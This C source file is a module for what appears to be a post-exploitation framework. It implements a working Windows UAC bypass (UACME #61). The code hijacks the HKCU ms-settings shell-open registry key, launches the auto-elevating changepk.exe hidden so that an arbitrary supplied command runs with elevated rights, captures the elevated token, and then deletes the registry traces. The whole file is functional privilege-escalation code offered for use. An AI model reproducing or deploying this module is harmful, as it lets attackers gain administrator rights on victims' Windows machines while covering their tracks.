#include "../../module_interface.h"
#include "../shared/elev_helpers.c"
#include <shellapi.h>
#include <shlobj.h>

// UACME #61 — slui.exe file handler hijack (target: changepk.exe)
//
// changepk.exe auto-elevates and resolves the ms-settings protocol.
// We hijack HKCU\Software\Classes\ms-settings\Shell\Open\command
// to intercept the elevated process creation. (slui.exe no longer
// fires this handler on Win 10/11; changepk.exe does.)

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "uac_slui",
    .description = "UAC bypass via changepk.exe ms-settings hijack (UACME #61)"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    const char* reg_path = "Software\\Classes\\ms-settings\\Shell\\Open\\command";
    HKEY hKey;

    char cmd_buf[1024];
    DWORD cmd_len;
    if (args && args_len > 0) {
        cmd_len = min(args_len, sizeof(cmd_buf) - 1);
        memcpy(cmd_buf, args, cmd_len);
        cmd_buf[cmd_len] = '\0';
    } else {
        _snprintf(cmd_buf, sizeof(cmd_buf),
            "cmd.exe /c \"whoami /groups > \"" ELEV_PROOF_PATH "\" & ping -n 25 127.0.0.1 >nul\"");
        cmd_len = (DWORD)strlen(cmd_buf);
    }

    LONG result = RegCreateKeyExA(HKEY_CURRENT_USER, reg_path, 0, NULL,
                                  REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL);
    if (result != ERROR_SUCCESS) {
        const char* err = "RegCreateKey failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    RegSetValueExA(hKey, NULL, 0, REG_SZ, (BYTE*)cmd_buf, cmd_len + 1);
    RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ, (BYTE*)"", 1);
    RegCloseKey(hKey);

    SHELLEXECUTEINFOA sei = { 0 };
    sei.cbSize = sizeof(sei);
    sei.lpFile = "C:\\Windows\\System32\\changepk.exe";
    sei.nShow  = SW_HIDE;
    sei.fMask  = SEE_MASK_NOCLOSEPROCESS;

    if (!ShellExecuteExA(&sei) || (UINT_PTR)sei.hInstApp <= 32) {
        RegDeleteTreeA(HKEY_CURRENT_USER, "Software\\Classes\\ms-settings");
        const char* err = "ShellExecuteEx changepk failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    if (args && args_len > 0) {
        WaitForSingleObject(sei.hProcess, 10000);
    } else {
        Sleep(1500);
        elev_wait_and_capture_token("cmd.exe", 20000);
        WaitForSingleObject(sei.hProcess, 30000);
    }
    CloseHandle(sei.hProcess);

    RegDeleteTreeA(HKEY_CURRENT_USER, "Software\\Classes\\ms-settings");

    const char* ok = "elevated via changepk.exe (ms-settings hijack)";
    *output_len = (DWORD)strlen(ok);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, ok, *output_len);
    return MOD_SUCCESS;
}
